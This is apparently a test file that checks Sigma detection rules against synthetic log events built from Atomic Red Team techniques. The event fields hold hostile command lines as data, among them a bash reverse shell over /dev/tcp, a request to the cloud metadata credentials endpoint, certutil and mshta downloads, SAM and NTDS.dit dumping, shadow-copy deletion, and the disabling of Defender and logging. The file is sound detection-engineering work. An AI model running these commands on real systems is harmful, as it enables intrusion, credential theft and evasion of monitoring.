/**
 * The Atomic Red Team tests the technique pages name, each with the event it should leave (written from
 * the test's own command, not recorded), graded by the rule the page says will or won't alert.
 */
import { beforeAll, describe, expect, it } from "bun:test";
import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { evaluate, initSync } from "@/lib/rsigma-wasm/pkg/rsigma_wasm";
import { extractLiveBlocks } from "@/lib/docsExamples";
import { resolveRuleAttributes } from "@/lib/docsEngine";

const PAGES = fileURLToPath(new URL("../../docs/pages/deeper", import.meta.url));

/** Named on a page, but the outcome depends on the domain, so no event is written for them */
const NOT_GRADED = new Set(["129efd28-8497-4c87-a1b0-73b9a870ca3e", "902f4ed2-1aba-4133-90f2-cff6d299d6da", "615bd568-2859-41b5-9aed-61f6a88e48dd"]);

const S = "C:\\Windows\\System32\\";
const cmd = (c: string, x = {}) => ({
  Image: S + "cmd.exe",
  OriginalFileName: "Cmd.Exe",
  ParentImage: S + "WindowsPowerShell\\v1.0\\powershell.exe",
  CommandLine: `"cmd.exe" /c ${c}`,
  ...x,
});
const p = (Image: string, OriginalFileName: string, CommandLine: string, x = {}) => ({
  Image,
  OriginalFileName,
  CommandLine,
  ParentImage: S + "cmd.exe",
  ParentCommandLine: "cmd.exe",
  User: "CONTOSO\\alice",
  ...x,
});
const H = "HKU\\S-1-5-21-1-2-3-1104_Classes\\";
const CASES: [page: string, rule: string, guid: string, alerts: boolean, event: Record<string, unknown>][] = [
  [
    "accessibility-features",
    "Accessibility binary debugger set",
    "3309f53e-b22b-4eb6-8fd2-a6cf58b355a9",
    true,
    {
      EventType: "SetValue",
      TargetObject: "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\osk.exe\\Debugger",
      Details: "C:\\windows\\system32\\cmd.exe",
    },
  ],
  [
    "accessibility-features",
    "Accessibility backdoor used at the logon screen",
    "934e90cf-29ca-48b3-863c-411737ad44e3",
    true,
    { Image: S + "sethc.exe", OriginalFileName: "Cmd.Exe", ParentImage: S + "winlogon.exe", CommandLine: "sethc.exe 211" },
  ],
  [
    "bits-jobs",
    "BITS job created by an unexpected process",
    "62a06ec5-5754-47d2-bcfc-123d8314c6ae",
    true,
    { EventID: 3, jobTitle: "AtomicBITS", processPath: S + "bitsadmin.exe" },
  ],
  [
    "bits-jobs",
    "Program started by a BITS job notification",
    "62a06ec5-5754-47d2-bcfc-123d8314c6ae",
    true,
    p(S + "notepad.exe", "NOTEPAD.EXE", S + "notepad.exe", {
      ParentImage: S + "svchost.exe",
      ParentCommandLine: "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s BITS",
    }),
  ],
  [
    "com-hijacking",
    "COM server registered in the user class hive",
    "48117158-d7be-441b-bc6a-d9e36e47b52b",
    true,
    {
      EventType: "SetValue",
      TargetObject: H + "CLSID\\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}\\InprocServer32\\(Default)",
      Details: "C:\\AtomicRedTeam\\ExternalPayloads\\AllTheThingsx64.dll",
      Image: S + "WindowsPowerShell\\v1.0\\powershell.exe",
    },
  ],
  [
    "cron-persistence",
    "Cron file or systemd timer created",
    "078e69eb-d9fb-450e-b9d0-2e118217c846",
    true,
    { TargetFilename: "/etc/cron.d/persistevil", Image: "/usr/bin/bash" },
  ],
  [
    "cron-persistence",
    "Cron file or systemd timer created",
    "f4983098-bb13-44fb-9b2c-46149961807b",
    true,
    { TargetFilename: "/etc/systemd/system/art-timer.timer", Image: "/usr/bin/bash" },
  ],
  [
    "hive-dumps",
    "Sensitive registry hive dumped",
    "5c2571d0-1572-416d-9676-812e64ca9f44",
    true,
    p(S + "reg.exe", "reg.exe", "reg  save HKLM\\sam C:\\Users\\alice\\AppData\\Local\\Temp\\sam"),
  ],
  [
    "ntds",
    "NTDS.dit copied from a domain controller",
    "2364e33d-ceab-4641-8468-bfb1d7cc2723",
    true,
    p(S + "ntdsutil.exe", "ntdsutil.exe", 'ntdsutil  "ac i ntds" "ifm" "create full C:\\Windows\\Temp\\ntds_T1003" q q'),
  ],
  [
    "ntds",
    "NTDS.dit copied from a domain controller",
    "c6237146-9ea6-4711-85c9-c56d263a6b03",
    true,
    cmd("copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\NTDS.dit C:\\Windows\\Temp\\ntds.dit"),
  ],
  [
    "ntds",
    "NTDS.dit copied from a domain controller",
    "dcebead7-6c28-4b4b-bf3c-79deb1b1fc7f",
    false,
    p(S + "vssadmin.exe", "VSSADMIN.EXE", "vssadmin.exe  create shadow /for=C:"),
  ],
  [
    "masquerading",
    "Svchost outside the system folders",
    "35eb8d16-9820-4423-a2a1-90c4f5edd9ca",
    true,
    p("C:\\Windows\\Temp\\svchost.exe", "svchost.exe", '"C:\\Windows\\Temp\\svchost.exe"'),
  ],
  [
    "masquerading",
    "Svchost with an unexpected parent",
    "35eb8d16-9820-4423-a2a1-90c4f5edd9ca",
    true,
    p("C:\\Windows\\Temp\\svchost.exe", "svchost.exe", '"C:\\Windows\\Temp\\svchost.exe"', { ParentImage: S + "WindowsPowerShell\\v1.0\\powershell.exe" }),
  ],
  [
    "renamed",
    "Renamed system binary",
    "5ba5a3d1-cf3c-4499-968a-a93155d1f717",
    true,
    p("C:\\Windows\\Temp\\lsass.exe", "Cmd.Exe", "C:\\Windows\\Temp\\lsass.exe  /B"),
  ],
  [
    "renamed",
    "Renamed system binary",
    "24136435-c91a-4ede-9da1-8b284a1c1a23",
    false,
    p("C:\\Users\\alice\\AppData\\Roaming\\svchost.exe", "wscript.exe", "svchost.exe x.vbs"),
  ],
  [
    "uac-bypass",
    "ms-settings protocol handler hijack",
    "58f641ea-12e3-499a-b684-44dee46bd182",
    true,
    { EventType: "SetValue", TargetObject: H + "ms-settings\\shell\\open\\command\\(Default)", Details: S + "cmd.exe" },
  ],
  [
    "uac-bypass",
    "ms-settings protocol handler hijack",
    "58f641ea-12e3-499a-b684-44dee46bd182",
    true,
    { EventType: "SetValue", TargetObject: H + "ms-settings\\shell\\open\\command\\DelegateExecute", Details: "(Empty)" },
  ],
  [
    "uac-bypass",
    "Child of an auto-elevating settings binary",
    "58f641ea-12e3-499a-b684-44dee46bd182",
    true,
    p(S + "cmd.exe", "Cmd.Exe", '"C:\\Windows\\System32\\cmd.exe"', { ParentImage: S + "fodhelper.exe", IntegrityLevel: "High" }),
  ],
  [
    "shadow-copies",
    "Shadow copies or recovery deleted",
    "43819286-91a9-4369-90ed-d31fb4da2c01",
    true,
    p(S + "vssadmin.exe", "VSSADMIN.EXE", "vssadmin.exe  delete shadows /all /quiet"),
  ],
  [
    "shadow-copies",
    "Shadow copies or recovery deleted",
    "39a295ca-7059-4a88-86f6-09556c1211e7",
    true,
    p(S + "WindowsPowerShell\\v1.0\\powershell.exe", "PowerShell.EXE", '"powershell.exe" & {Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}}'),
  ],
  [
    "wmi-subscriptions",
    "New WMI event consumer",
    "3c64f177-28e2-49eb-a799-d767b24dd1e0",
    true,
    {
      EventID: 20,
      EventType: "WmiConsumerEvent",
      Operation: "Created",
      Name: '"AtomicRedTeam-WMIPersistence-CommandLineEventConsumer-Example"',
      Type: "Command Line",
      Destination: '"C:\\\\Windows\\\\System32\\\\notepad.exe"',
      User: "CONTOSO\\alice",
    },
  ],
  [
    "remote-services",
    "Remote service runs a shell or an ADMIN$ binary",
    "2382dee2-a75f-49aa-9378-f52df6ed3fb1",
    true,
    {
      EventID: 7045,
      Provider_Name: "Service Control Manager",
      ServiceName: "ARTService",
      ImagePath: "C:\\Windows\\system32\\cmd.exe /c powershell.exe -nop -w hidden -command New-Item -ItemType File C:\\art-marker.txt",
    },
  ],
  [
    "scheduled-tasks",
    "Scheduled task runs from a user folder or script host",
    "af9fd58f-c4ac-4bf2-a9ba-224b71ff25fd",
    false,
    { EventID: 4698, TaskName: "\\AtomicTask", TaskContent: "<Exec><Command>calc.exe</Command></Exec>" },
  ],
  [
    "scheduled-tasks",
    "Scheduled task runs from a user folder or script host",
    "e895677d-4f06-49ab-91b6-ae3742d0a2ba",
    true,
    {
      EventID: 4698,
      TaskName: "\\ATOMIC-T1053.005",
      TaskContent:
        '<Exec><Command>cmd</Command><Arguments>/c start /min "" powershell.exe -Command IEX([System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String((Get-ItemProperty -Path HKCU:\\SOFTWARE\\ATOMIC-T1053.005).test)))</Arguments></Exec>',
    },
  ],
  [
    "named-pipes",
    "Cobalt Strike named pipe",
    "7a48f482-246f-4aeb-9837-21c271ebf244",
    true,
    { PipeName: "\\postex_1234", Image: "C:\\AtomicRedTeam\\ExternalPayloads\\build\\namedpipes_executor.exe" },
  ],
  [
    "iam-persistence",
    "IAM user backdoored by another identity",
    "8822c3b0-d9f9-4daf-a043-491160a31122",
    true,
    {
      eventSource: "iam.amazonaws.com",
      eventName: "CreateAccessKey",
      userIdentity: { type: "IAMUser", userName: "tester" },
      requestParameters: { userName: "atomicredteam" },
      responseElements: { accessKey: { userName: "atomicredteam" } },
    },
  ],
  [
    "kubernetes-exec",
    "Exec into a pod or privileged workload created",
    "d03bfcd3-ed87-49c8-8880-44bb772dea4b",
    true,
    {
      verb: "get",
      objectRef: { resource: "pods", subresource: "exec", name: "busybox", namespace: "default" },
      user: { username: "alice" },
      responseStatus: { code: 101 },
    },
  ],
  [
    "ldap-recon",
    "AD enumeration with AdFind or SharpHound",
    "e1ec8d20-509a-4b9a-b820-06c9b2da8eb7",
    true,
    p(
      "C:\\AtomicRedTeam\\ExternalPayloads\\AdFind.exe",
      "AdFind.exe",
      '"C:\\AtomicRedTeam\\atomics\\..\\ExternalPayloads\\AdFind.exe"  -f (objectcategory=person)',
    ),
  ],
  [
    "run-keys",
    "Run key points at a user folder or script host",
    "e55be3fd-3521-4610-9d1a-e210e42dcf05",
    true,
    {
      EventType: "SetValue",
      Image: S + "reg.exe",
      TargetObject: "HKU\\S-1-5-21-1-2-3-1104\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Atomic Red Team",
      Details: "C:\\Users\\Public\\AtomicRedTeam.exe",
    },
  ],
  [
    "dns-tunnelling",
    "DNS query with a long label",
    "fef31710-223a-40ee-8462-a396d6b66978",
    true,
    {
      QueryName: "120.atomicredteamatomicredteamatomicredteamatomicredteamatomicredte.a.a.a.127.0.0.1.nip.io",
      Image: S + "WindowsPowerShell\\v1.0\\powershell.exe",
    },
  ],
  [
    "dns-tunnelling",
    "DNS query with a long label",
    "1700f5d6-5a44-487b-84de-bc66f507b0a6",
    false,
    { QueryName: "atomicredteam-48213.127.0.0.1.nip.io", Image: S + "WindowsPowerShell\\v1.0\\powershell.exe" },
  ],
  [
    "encoded",
    "Encoded PowerShell fetches a URL",
    "a50d5a97-2531-499e-a1de-5544c74432c6",
    true,
    p(
      S + "WindowsPowerShell\\v1.0\\powershell.exe",
      "PowerShell.EXE",
      "powershell.exe -EncodedCommand " + Buffer.from("Write-Host https://example.com", "utf16le").toString("base64"),
    ),
  ],
  [
    "container-escape",
    "Container started with access to the host",
    "0b2f9520-a17a-4671-9dba-3bd034099fff",
    true,
    { Image: "/usr/bin/nsenter", ParentImage: "/usr/bin/containerd-shim-runc-v2", User: "root", CommandLine: "nsenter --mount=/proc/1/ns/mnt -- /bin/bash" },
  ],
  [
    "office-child-processes",
    "Office application starts a script host or LOLBin",
    "9215ea92-1ded-41b7-9cd6-79f9a78397aa",
    true,
    p(S + "cmd.exe", "Cmd.Exe", "cmd.exe /c C:\\Users\\alice\\AppData\\Local\\Temp\\art1204.bat", {
      ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    }),
  ],
  [
    "metadata-credentials",
    "Instance role credentials requested from a command line",
    "c9aa1ca4-04df-4623-adac-1f199ca5ce42",
    true,
    { Image: "/usr/bin/curl", CommandLine: "curl -s --connect-timeout 2 -m 5 http://169.254.169.254/latest/meta-data/iam/security-credentials/" },
  ],
  [
    "cloudtrail-stopped",
    "CloudTrail or GuardDuty switched off or narrowed",
    "9c10dc6b-20bd-403a-8e67-50ef7d07ed4e",
    true,
    {
      eventSource: "cloudtrail.amazonaws.com",
      eventName: "StopLogging",
      userIdentity: { type: "IAMUser", userName: "tester" },
      requestParameters: { name: "redatomictesttrail" },
    },
  ],
  [
    "lolbin-downloads",
    "LOLBin connects to an external address",
    "2b080b99-0deb-4d51-af0f-833d37c4ca6a",
    true,
    { Image: S + "curl.exe", Initiated: "true", DestinationIp: "203.0.113.9", DestinationPort: "443" },
  ],
  [
    "lolbin-downloads",
    "LOLBin connects to an external address",
    "dd3b61dd-7bbc-48cd-ab51-49ad1a776df0",
    true,
    { Image: S + "certutil.exe", Initiated: "true", DestinationIp: "203.0.113.9", DestinationPort: "443" },
  ],
  [
    "defender-tampering",
    "Defender protection disabled or excluded",
    "c531aa6e-9c97-4b29-afee-9b7be6fc8a64",
    true,
    p(S + "WindowsPowerShell\\v1.0\\powershell.exe", "PowerShell.EXE", '"powershell.exe" & {Set-MpPreference -drtm $True Set-MpPreference -dbm $True}'),
  ],
  [
    "defender-tampering",
    "Defender protection disabled or excluded",
    "59d386fc-3a4b-41b8-850d-9e3eee24dfe4",
    false,
    p(
      S + "wbem\\WMIC.exe",
      "wmic.exe",
      'wmic.exe  /Namespace:\\\\root\\Microsoft\\Windows\\Defender class MSFT_MpPreference call Add ExclusionPath="ATOMICREDTEAM"',
    ),
  ],
  [
    "defender-tampering",
    "Defender protection changed",
    "59d386fc-3a4b-41b8-850d-9e3eee24dfe4",
    true,
    { EventID: 5007, NewValue: "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\ATOMICREDTEAM = 0x0" },
  ],
  [
    "defender-tampering",
    "Defender weakened with mdatp",
    "40074085-dbc8-492b-90a3-11bcfc52fda8",
    true,
    { Image: "/usr/bin/sudo", CommandLine: "sudo mdatp config real-time-protection --value disabled" },
  ],
  [
    "iso-lnk-delivery",
    "LOLBin started from a mounted image",
    "c2587b8d-743d-4985-aa50-c83394eaeb68",
    true,
    p(S + "cmd.exe", "Cmd.Exe", '"C:\\Windows\\system32\\cmd.exe" /c start rundll32 AllTheThingsx64.dll,#2', {
      CurrentDirectory: "E:\\",
      ParentImage: "C:\\Windows\\explorer.exe",
    }),
  ],
  [
    "ntp-hijacking",
    "Time provider DLL set to an unknown path",
    "df1efab7-bc6d-4b88-8be9-91f55ae017aa",
    true,
    {
      Image: S + "reg.exe",
      EventType: "SetValue",
      TargetObject: String.raw`HKLM\System\CurrentControlSet\Services\W32Time\TimeProviders\AtomicTest\DllName`,
      Details: String.raw`C:\Users\Public\AtomicTest.dll`,
    },
  ],
  [
    "egress",
    "Rundll32 connects to a public address",
    "57ba4ce9-ee7a-4f27-9928-3c70c489b59d",
    true,
    { Image: S + "rundll32.exe", Initiated: "true", DestinationIp: "203.0.113.80" },
  ],
];

/** Commands a page gives in place of an atomic */
const COMMANDS: [page: string, rule: string, command: string, alerts: boolean, event: Record<string, unknown>][] = [
  [
    "pass-the-hash",
    "NewCredentials logon with seclogo",
    "runas /netonly",
    true,
    {
      EventID: 4624,
      LogonType: "9",
      LogonProcessName: "seclogo",
      AuthenticationPackageName: "Negotiate",
      TargetUserName: "alice",
      TargetOutboundUserName: "nobody",
      Computer: "WS05.contoso.com",
    },
  ],
  [
    "wmi-execution",
    "Remote WMI process creation",
    "Win32_Process Create",
    true,
    p(S + "cmd.exe", "Cmd.Exe", "cmd.exe /c whoami", { ParentImage: S + "wbem\\WmiPrvSE.exe" }),
  ],
  [
    "wmi-execution",
    "Remote WMI process creation",
    "T1047 with notepad.exe",
    false,
    p(S + "notepad.exe", "NOTEPAD.EXE", "notepad.exe", { ParentImage: S + "wbem\\WmiPrvSE.exe" }),
  ],
  [
    "rdp-tunnelling",
    "RDP forwarded through plink or ssh",
    "ssh.exe -R",
    true,
    p(S + "OpenSSH\\ssh.exe", "", "ssh.exe  -N -R 13389:127.0.0.1:3389 nobody@192.0.2.10"),
  ],
  [
    "rdp-tunnelling",
    "RDP forwarded through plink or ssh",
    "T1572 with ngrok",
    false,
    p("C:\\Users\\Public\\ngrok\\ngrok.exe", "", '"C:\\Users\\Public\\ngrok\\ngrok.exe" tcp 3389'),
  ],
  [
    "container-escape",
    "Container started with access to the host",
    "docker run --privileged",
    true,
    { Image: "/usr/bin/docker", ParentImage: "/usr/bin/bash", User: "alice", CommandLine: "docker run --rm --privileged alpine true" },
  ],
  [
    "clickfix",
    "Download command pasted into the Run dialog",
    "mshta from Win+R",
    true,
    {
      Image: "C:\\Windows\\explorer.exe",
      EventType: "SetValue",
      TargetObject: "HKU\\S-1-5-21-1-2-3-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a",
      Details: "mshta http://localhost/test.hta\\1",
    },
  ],
  [
    "clickfix",
    "Pasted command started by Explorer or a browser",
    "mshta from Win+R",
    true,
    p(S + "mshta.exe", "MSHTA.EXE", '"C:\\Windows\\System32\\mshta.exe" http://localhost/test.hta', { ParentImage: "C:\\Windows\\explorer.exe" }),
  ],
  [
    "clickfix",
    "Download command pasted into the Run dialog",
    "T1204.002 RunMRU",
    false,
    {
      Image: S + "WindowsPowerShell\\v1.0\\powershell.exe",
      EventType: "SetValue",
      TargetObject: "HKU\\S-1-5-21-1-2-3-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\atomictest",
      Details: '"C:\\Windows\\System32\\mshta.exe" http://localhost/hello6.hta',
    },
  ],
  [
    "spraying",
    "Failed network logon",
    "net use by IP address",
    true,
    { EventID: 4625, LogonType: 3, TargetUserName: "spraytest1", IpAddress: "198.51.100.23", SubStatus: "0xc0000064" },
  ],
  [
    "adcs-abuse",
    "Kerberos TGT requested with a certificate",
    "certipy auth",
    true,
    {
      EventID: 4768,
      TargetUserName: "certtest",
      Status: "0x0",
      PreAuthType: "16",
      IpAddress: "::ffff:198.51.100.23",
      CertIssuerName: "contoso-CA01-CA",
    },
  ],
  [
    "coercion",
    "Authentication coercion pipe opened",
    "opening the netdfs pipe",
    true,
    {
      EventID: 5145,
      SubjectUserName: "alice",
      IpAddress: "198.51.100.23",
      ShareName: "\\\\*\\IPC$",
      RelativeTargetName: "netdfs",
    },
  ],
  [
    "coercion",
    "Authentication coercion pipe opened",
    "T1187 PetitPotam as alice",
    false,
    {
      EventID: 5145,
      SubjectUserName: "alice",
      IpAddress: "198.51.100.23",
      ShareName: "\\\\*\\IPC$",
      RelativeTargetName: "lsarpc",
    },
  ],
  [
    "shadow-credentials",
    "Key credential added to an AD object",
    "Whisker add",
    true,
    {
      EventID: 5136,
      SubjectUserName: "alice",
      ObjectClass: "user",
      ObjectDN: "CN=keytest,OU=Test,DC=contoso,DC=com",
      AttributeLDAPDisplayName: "msDS-KeyCredentialLink",
      OperationType: "%%14674",
    },
  ],
  [
    "dll-sideloading",
    "Unsigned DLL loaded by a process in a user-writable folder",
    "GUP.exe from Public",
    true,
    { Image: "C:\\Users\\Public\\gup\\GUP.exe", ImageLoaded: "C:\\Users\\Public\\gup\\libcurl.dll", Signed: "false" },
  ],
  [
    "dll-sideloading",
    "Unsigned DLL loaded by a process in a user-writable folder",
    "T1574.001 GUP.exe where the atomic puts it",
    false,
    {
      Image: "C:\\AtomicRedTeam\\atomics\\T1574.002\\bin\\GUP.exe",
      ImageLoaded: "C:\\AtomicRedTeam\\atomics\\T1574.002\\bin\\libcurl.dll",
      Signed: "false",
    },
  ],
  [
    "lineage",
    "Request-serving process starts recon",
    "exec -a ipykernel_launcher",
    true,
    {
      Image: "/usr/bin/whoami",
      CommandLine: "whoami",
      ParentImage: "/usr/bin/bash",
      ParentCommandLine: "python3 -m ipykernel_launcher -c whoami; true",
    },
  ],
  [
    "log-tampering",
    "Event log cleared or audit policy disabled",
    "wevtutil cl",
    true,
    p(S + "wevtutil.exe", "wevtutil.exe", `"C:\\Windows\\system32\\wevtutil.exe" cl Microsoft-Windows-IKE/Operational`),
  ],
  [
    "log-tampering",
    "Event log cleared",
    "wevtutil cl",
    true,
    { EventID: 104, Provider_Name: "Microsoft-Windows-Eventlog", Channel: "Microsoft-Windows-IKE/Operational" },
  ],
  [
    "log-tampering",
    "Linux audit rules removed or auditing disabled",
    "auditctl -W",
    true,
    { type: "CONFIG_CHANGE", op: "remove_rule", key: "sigma_test", auid: "1003" },
  ],
  ["log-tampering", "Linux log files deleted or journal vacuumed", "rm -f", true, { Image: "/usr/bin/rm", CommandLine: "rm -f /var/log/messages.sigma-test" }],
  ["log-tampering", "macOS unified log or log files erased", "rm -f", true, { Image: "/bin/rm", CommandLine: "rm -f /var/log/messages.sigma-test" }],
  [
    "silent-hosts",
    "Log collector blocked from the command line",
    "netsh add rule",
    true,
    p(S + "netsh.exe", "netsh.exe", 'netsh advfirewall firewall add rule name="sigma-test" dir=out action=block remoteip=192.0.2.99'),
  ],
  [
    "silent-hosts",
    "Log collector blocked from the command line",
    "netsh delete rule",
    false,
    p(S + "netsh.exe", "netsh.exe", "netsh advfirewall firewall delete rule name=sigma-test"),
  ],
  [
    "silent-hosts",
    "Outbound block rule added to Windows Firewall",
    "netsh add rule",
    true,
    { EventID: 2004, Direction: 2, Action: 2, RuleName: "sigma-test", RemoteAddresses: "192.0.2.99" },
  ],
  [
    "silent-hosts",
    "Outbound log traffic dropped with iptables or nft",
    "iptables -A",
    true,
    { Image: "/usr/sbin/iptables", CommandLine: "iptables -A OUTPUT -d 192.0.2.99 -j DROP" },
  ],
  ["silent-hosts", "Log forwarder stopped on Linux", "systemctl restart", true, { type: "SERVICE_STOP", unit: "rsyslog", auid: "4294967295" }],
  [
    "time-tampering",
    "System clock set from the command line",
    "Set-Date",
    true,
    p(S + "WindowsPowerShell\\v1.0\\powershell.exe", "PowerShell.EXE", 'powershell.exe -Command "Set-Date (Get-Date).AddMinutes(2)"'),
  ],
  [
    "time-tampering",
    "System time changed",
    "Set-Date",
    true,
    { EventID: 4616, ProcessName: S + "WindowsPowerShell\\v1.0\\powershell.exe", SubjectUserSid: "S-1-5-21-1-2-3-1104" },
  ],
  [
    "time-tampering",
    "Linux system clock changed",
    "date -s",
    true,
    { type: "SYSCALL", key: "time", syscall: "clock_settime", exe: "/usr/bin/date", auid: "1003" },
  ],
  ["ld-preload", "ld.so.preload written", ": >>", true, { type: "SYSCALL", key: "ld_preload", syscall: "openat", exe: "/usr/bin/dash", auid: "1003" }],
  [
    "ld-preload",
    "LD_PRELOAD set on a command line",
    "LD_PRELOAD= ls",
    true,
    { Image: "/usr/bin/bash", ParentImage: "/usr/bin/bash", CommandLine: "bash -c LD_PRELOAD= ls /dev/null" },
  ],
  [
    "reverse-shells",
    "Reverse shell command line",
    "bash -i",
    true,
    { Image: "/usr/bin/bash", ParentImage: "/usr/bin/timeout", CommandLine: "bash -c bash -i >& /dev/tcp/192.0.2.10/4444 0>&1" },
  ],
  ["reverse-shells", "Shell opened a network connection", "bash -i", true, { Image: "/usr/bin/bash", DestinationIp: "192.0.2.10", DestinationPort: 4444 }],
  ["secrets-sweeps", "Credential store read", "head -c 0", true, { type: "SYSCALL", key: "cred_aws", exe: "/usr/bin/head", auid: "1003", node: "dev07" }],
  [
    "inbox-rules",
    "Inbox rule or mailbox forwarding that hides or exports mail",
    "New-InboxRule -DeleteMessage",
    true,
    {
      Operation: "New-InboxRule",
      UserId: "admin@contoso.com",
      Parameters: [
        { Name: "Name", Value: "sigma-test" },
        { Name: "SubjectContainsWords", Value: "sigma-test-7f3a" },
        { Name: "DeleteMessage", Value: "True" },
      ],
    },
  ],
  [
    "obfuscation",
    "Cmd starts certutil, obfuscated or not",
    "carets from PowerShell",
    true,
    p(S + "cmd.exe", "Cmd.Exe", '"C:\\Windows\\system32\\cmd.exe" /c "c^ertu^til -?"'),
  ],
  [
    "windash",
    "Certutil downloads a file",
    "certutil /urlcache",
    true,
    p(S + "certutil.exe", "CertUtil.exe", '"C:\\Windows\\system32\\certutil.exe" /urlcache /f http://127.0.0.1:9/test.txt C:\\Users\\alice\\test.txt'),
  ],
  [
    "device-code-phishing",
    "Device code sign-in to Entra ID",
    "az login",
    true,
    { AuthenticationProtocol: "deviceCode", ResultType: "0", UserPrincipalName: "sigma-test@contoso.com", IPAddress: "192.0.2.20" },
  ],
  [
    "device-code-phishing",
    "Device code sign-in to Entra ID",
    "az login, flow blocked",
    false,
    { AuthenticationProtocol: "deviceCode", ResultType: "53003", UserPrincipalName: "sigma-test@contoso.com", IPAddress: "192.0.2.20" },
  ],
  [
    "golden-saml",
    "AD FS DKM secret read",
    "Get-ADObject",
    true,
    {
      EventID: 4662,
      ObjectServer: "DS",
      SubjectUserName: "adm_jdoe",
      ObjectType: "%{5cb41ed0-0e4c-11d0-a286-00aa003049e2}",
      Properties: "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed}",
    },
  ],
  [
    "mfa-fatigue",
    "Okta Verify push sent",
    "Okta sign-in",
    true,
    { eventType: "system.push.send_factor_verify_push", actor: { alternateId: "sigma-test@example.com" } },
  ],
  [
    "oauth-consent",
    "User consented to an app with mail or file access",
    "Connect-MgGraph",
    true,
    {
      OperationName: "Consent to application",
      Result: "success",
      TargetResources: [
        {
          id: "00000000-0000-0000-0000-000000000001",
          modifiedProperties: [{ displayName: "ConsentAction.Permissions", newValue: "Scope: Mail.Read openid profile" }],
        },
      ],
    },
  ],
  [
    "honeytokens",
    "Kerberos activity for a decoy account",
    "klist get",
    true,
    { EventID: 4769, ServiceName: "svc_sqlreport", TargetUserName: "alice@CONTOSO.COM" },
  ],
  [
    "honeytokens",
    "Decoy AWS access key used",
    "aws sts get-caller-identity",
    true,
    { eventName: "GetCallerIdentity", userIdentity: { accessKeyId: "AKIAIOSFODNN7EXAMPLE" } },
  ],
  [
    "edr-silencing",
    "EDRSilencer command line",
    "EDRSilencer block",
    true,
    { Image: String.raw`C:\Tools\EDRSilencer.exe`, CommandLine: String.raw`.\EDRSilencer.exe block C:\Windows\System32\curl.exe` },
  ],
  [
    "edr-silencing",
    "Outbound block filter added for one application",
    "EDRSilencer block",
    true,
    {
      EventID: 5447,
      ChangeType: "Add",
      Action: "Block",
      LayerName: "ALE Connect v4 Layer",
      Conditions: "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971}",
      ProviderKey: "{00000000-0000-0000-0000-000000000000}",
    },
  ],
  ["saas-hunting", "Okta MFA reset or deactivated", "reset_factors", true, { eventType: "user.mfa.factor.reset_all" }],
  [
    "agent-banners",
    "Agent output banners on the command line",
    "echo banner",
    true,
    { Image: "/usr/bin/bash", User: "alice", CommandLine: 'bash -c echo "===SIGMA_TEST==="; id' },
  ],
  ["hallucinations", "Logon for a guessed account name", "net use", true, { EventID: 4776, Status: "0xc0000064", TargetUserName: "svc_sigma_test" }],
  [
    "hallucinations",
    "Query for a non-existent credential table",
    "psql",
    true,
    { state_code: "42P01", statement: "SELECT * FROM user_credentials_sigma_test" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "GetCallerIdentity",
    true,
    { eventName: "GetCallerIdentity", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "ListUsers",
    true,
    { eventName: "ListUsers", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "ListRoles",
    true,
    { eventName: "ListRoles", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "ListPolicies",
    true,
    { eventName: "ListPolicies", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "ListBuckets",
    true,
    { eventName: "ListBuckets", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "ListFunctions20150331",
    true,
    { eventName: "ListFunctions20150331", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "DescribeInstances",
    true,
    { eventName: "DescribeInstances", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "DescribeVpcs",
    true,
    { eventName: "DescribeVpcs", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "DescribeSubnets",
    true,
    { eventName: "DescribeSubnets", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  [
    "identity-grouping",
    "AWS discovery or denied call",
    "DescribeSecurityGroups",
    true,
    { eventName: "DescribeSecurityGroups", userIdentity: { type: "AssumedRole" }, sourceIPAddress: "198.51.100.7" },
  ],
  ["machine-speed", "Interactive recon command", "whoami", true, { Image: "/usr/bin/whoami", User: "alice", CommandLine: "/usr/bin/whoami" }],
  [
    "byovd",
    "Kernel driver service created with sc",
    "sc create",
    true,
    p(S + "sc.exe", "sc.exe", String.raw`"C:\Windows\system32\sc.exe" create sigma-test binPath= C:\Windows\Temp\sigma-test.sys type= kernel`),
  ],
  ["byovd", "Kernel driver service created with sc", "sc delete", false, p(S + "sc.exe", "sc.exe", String.raw`"C:\Windows\system32\sc.exe" delete sigma-test`)],
];

beforeAll(() => {
  initSync({ module: readFileSync(fileURLToPath(new URL("../rsigma-wasm/pkg/rsigma_wasm_bg.wasm", import.meta.url))) });
});

